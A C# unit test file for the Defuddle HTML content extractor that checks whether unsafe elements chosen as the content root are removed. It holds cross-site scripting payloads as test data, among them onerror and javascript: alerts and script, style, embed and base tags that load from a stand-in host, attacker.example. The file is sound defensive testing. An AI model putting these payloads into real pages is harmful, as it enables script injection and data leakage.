// Copyright (c) 2025 Steph Ango (@kepano)
// Copyright (c) 2026 Darío Kondratiuk
// SPDX-License-Identifier: MIT

namespace Defuddle.Tests.TemplateSanitization;

public sealed class UnsafeRootElementSanitizationTests
{
    private const string Url = "https://example.com/root";
    private const string Para =
        "<p>Lorem ipsum dolor sit amet consectetur adipiscing elit sed do eiusmod tempor incididunt ut labore et dolore magna aliqua ut enim ad minim veniam quis nostrud exercitation ullamco laboris.</p>";

    private const string RootPayload =
        "<img src=\"x\" onerror=\"alert(document.domain)\"><script>alert(1)</script><a href=\"javascript:alert(2)\">z</a><iframe srcdoc=\"&lt;script&gt;alert(3)&lt;/script&gt;\"></iframe>";

    private static string PageWithRoot(string root) =>
        "<!DOCTYPE html><html><head><title>Unsafe root</title></head><body>"
        + root
        + "<article><h1>Unsafe root</h1>"
        + Para
        + Para
        + "</article></body></html>";

    private static Task<DefuddleResponse> ParseAsync(string html, string selector) =>
        TestHelpers.DefuddleAsync(html, Url, new DefuddleOptions { ContentSelector = selector });

    private static void AssertNothingUnsafe(string content)
    {
        Assert.Equal(string.Empty, content);
        Assert.DoesNotContain("javascript:", content);
        Assert.DoesNotContain("alert", content);
        Assert.DoesNotContain("attacker.example", content);
    }

    [Fact]
    public async Task OmitsATemplateNamedByContentSelector() =>
        AssertNothingUnsafe(
            (
                await ParseAsync(
                    PageWithRoot("<template id=\"payload\">" + RootPayload + "</template>"),
                    "template"
                )
            ).Content
        );

    [Theory]
    [InlineData("script", "<script id=\"payload\">alert(1)</script>")]
    [InlineData(
        "external script",
        "<script id=\"payload\" src=\"https://attacker.example/payload.js\"></script>"
    )]
    [InlineData(
        "style",
        "<style id=\"payload\">@import url(\"http://attacker.example/leak.css\");</style>"
    )]
    [InlineData(
        "object",
        "<object id=\"payload\" data=\"javascript:alert(1)\"><img src=\"x\" onerror=\"alert(2)\"></object>"
    )]
    [InlineData("embed", "<embed id=\"payload\" src=\"https://attacker.example/payload.html\">")]
    [InlineData("base", "<base id=\"payload\" href=\"https://attacker.example/\">")]
    public async Task OmitsAnElementNamedByContentSelector(string tag, string root)
    {
        var result = await ParseAsync(PageWithRoot(root), "#payload");

        Assert.True(result.Content.Length == 0, tag);
        AssertNothingUnsafe(result.Content);
    }

    [Fact]
    public async Task ASafeRootSelectedByContentSelectorStillKeepsItsContent()
    {
        var html =
            "<!DOCTYPE html><html><head><title>Safe root</title></head><body><section id=\"payload\"><p>Keep this sentence intact.</p>"
            + Para
            + "</section></body></html>";

        var result = await ParseAsync(html, "#payload");

        Assert.Contains("Keep this sentence intact.", result.Content);
    }

    [Fact]
    public async Task PreservesAMixedCaseMathScriptRoot()
    {
        var result = await ParseAsync(
            PageWithRoot("<script id=\"payload\" type=\"Math/TeX\">E = mc^2</script>"),
            "#payload"
        );

        Assert.Contains("type=\"Math/TeX\"", result.Content);
        Assert.Contains("E = mc^2", result.Content);
    }
}
